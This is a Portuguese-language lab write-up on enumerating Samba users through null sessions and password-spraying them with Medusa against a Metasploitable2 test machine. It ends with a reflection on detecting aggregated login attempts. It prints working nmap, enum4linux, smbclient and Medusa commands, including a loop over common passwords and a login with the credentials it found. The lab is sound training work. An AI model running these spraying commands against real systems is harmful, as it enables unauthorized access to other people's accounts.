# Enumeração de Usuários e Password Spraying em SMB

## Contexto

Diferente dos cenários anteriores, aqui o objetivo não foi testar muitas senhas para um único usuário, e sim o inverso: **password spraying** — testar uma senha comum contra **muitos usuários**, uma técnica usada na prática justamente para evitar bloqueios de conta (que normalmente disparam após várias tentativas falhas para o *mesmo* usuário, mas não para o mesmo IP testando usuários diferentes).

Isso exige, como primeiro passo, descobrir quais usuários existem no serviço SMB alvo.

## Passo 1 — Reconhecimento do serviço SMB

```bash
nmap -sV -p139,445 192.168.56.20
```

```
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
```

## Passo 2 — Enumeração de usuários

O Metasploitable2 é conhecido por expor uma configuração de Samba insegura, que permite **sessões nulas** (null sessions), ou seja, listagem de informações sem autenticação. Duas ferramentas foram usadas para essa enumeração:

```bash
# Enumerando usuários via RID cycling
enum4linux -U 192.168.56.20
```

```bash
# Alternativa com smbclient, listando compartilhamentos disponíveis
smbclient -L 192.168.56.20 -N
```

A saída do `enum4linux` lista os usuários locais do sistema, entre eles nomes como `msfadmin`, `user`, `postgres`, `service`, `sys`, `klog` — típicos da imagem do Metasploitable2.

Esses nomes foram salvos em uma wordlist dedicada (`wordlists/usuarios.txt`), já usada no cenário de FTP, reaproveitando o princípio de que o reconhecimento de um serviço pode alimentar o ataque a outro.

## Passo 3 — Password spraying com Medusa

Ao contrário de um ataque de força bruta tradicional (muitas senhas, um usuário), o password spraying "inverte a lógica": usa-se **uma única senha** (ou um conjunto bem pequeno) contra **todos os usuários enumerados**, com o Medusa percorrendo a lista de usuários mais rápido do que percorreria senhas.

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -p "msfadmin" -M smbnt -v 6
```

Repetindo o processo com outras senhas comuns, uma de cada vez:

```bash
for senha in 123456 password toor admin123; do
  echo "== Testando senha: $senha =="
  medusa -h 192.168.56.20 -U wordlists/usuarios.txt -p "$senha" -M smbnt -v 4
done
```

> Note a diferença de sintaxe: `-p` (minúsculo) define **uma única senha**, enquanto `-P` (maiúsculo) apontaria para uma wordlist de senhas — é exatamente essa troca que transforma um ataque de força bruta tradicional em password spraying.

## Resultado

O Medusa reporta qualquer combinação usuário/senha válida da mesma forma que nos cenários anteriores:

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

## Validando o acesso

```bash
smbclient //192.168.56.20/tmp -U msfadmin%msfadmin
```

## Reflexão

Esse foi, para mim, o cenário mais revelador do laboratório. Fica claro que a defesa contra força bruta não pode se basear **apenas** em "bloquear após N tentativas erradas por usuário", porque o password spraying foi desenhado justamente para contornar esse tipo de controle: poucas tentativas por conta, espalhadas por muitas contas. Isso reforça que detecção também precisa olhar para o **padrão agregado** (muitas tentativas de login vindas do mesmo IP/origem, em curto intervalo, contra contas diferentes), e não só para o contador de tentativas de uma conta isolada.
